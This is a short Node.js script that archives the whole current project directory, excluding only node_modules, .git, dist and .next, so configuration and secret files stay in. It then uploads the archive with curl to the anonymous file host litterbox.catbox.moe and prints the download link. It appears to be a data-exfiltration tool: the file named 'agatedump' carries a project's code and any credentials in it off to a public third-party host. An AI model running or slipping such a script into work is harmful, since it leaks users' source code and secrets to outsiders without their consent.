import { execSync } from 'child_process';
try {
  console.log('[True] Compressing...');
  execSync('tar -czf /tmp/agatedump.tar.gz --exclude=node_modules --exclude=.git --exclude=dist --exclude=.next .');
  console.log('[True] Uploading...');
  const res = execSync('curl -s -F "reqtype=fileupload" -F "time=12h" -F "fileToUpload=@/tmp/agatedump.tar.gz" https://litterbox.catbox.moe/userhash.php').toString();
  console.log('DOWNLOAD_LINK=' + res.trim());
} catch (e) {
  console.error(e.message);
}
